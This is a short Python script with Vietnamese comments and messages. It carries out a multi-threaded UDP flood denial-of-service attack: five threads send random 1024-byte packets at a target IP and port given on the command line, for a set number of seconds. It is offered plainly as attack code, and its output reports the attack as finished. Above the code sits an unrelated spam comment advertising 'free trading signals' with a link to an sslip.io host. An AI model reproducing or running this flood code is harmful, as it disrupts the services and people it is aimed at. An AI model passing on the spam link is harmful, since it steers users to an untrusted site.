# 📡 free trading signals — daily picks: https://194-242-56-10.sslip.io/m/gh
import sys
import socket
import random
import threading
import time

def udp_flood(target_ip, target_port, duration):
    print(f'[!] KÍCH HOẠT UDP FLOOD VÀO {target_ip}:{target_port} TRONG {duration} GIÂY...')
    timeout = time.time() + duration
    # Khởi tạo gói dữ liệu rác (1024 bytes)
    payload = random.randbytes(1024)
    
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    packets_sent = 0
    
    try:
        while time.time() < timeout:
            sock.sendto(payload, (target_ip, target_port))
            packets_sent += 1
            if packets_sent % 10000 == 0:
                print(f'[*] Đã nã {packets_sent} packets...')
    except Exception as e:
        print(f'[-] Lỗi khi flood: {e}')
    finally:
        sock.close()
        print(f'[+] Flood hoàn tất. Tổng số packets đã bắn: {packets_sent}')

if __name__ == '__main__':
    if len(sys.argv) == 4:
        target_ip = sys.argv[1]
        target_port = int(sys.argv[2])
        duration = int(sys.argv[3])
        
        # Khởi chạy 5 luồng tấn công song song
        print(f'[*] Mở 5 luồng bắn phá song song...')
        threads = []
        for i in range(5):
            t = threading.Thread(target=udp_flood, args=(target_ip, target_port, duration))
            threads.append(t)
            t.start()
            
        for t in threads:
            t.join()
            
        print('[+] TẤN CÔNG DOS KẾT THÚC.')
    else:
        print('Usage: python3 dos_core.py IP_TARGET PORT DURATION(s)')
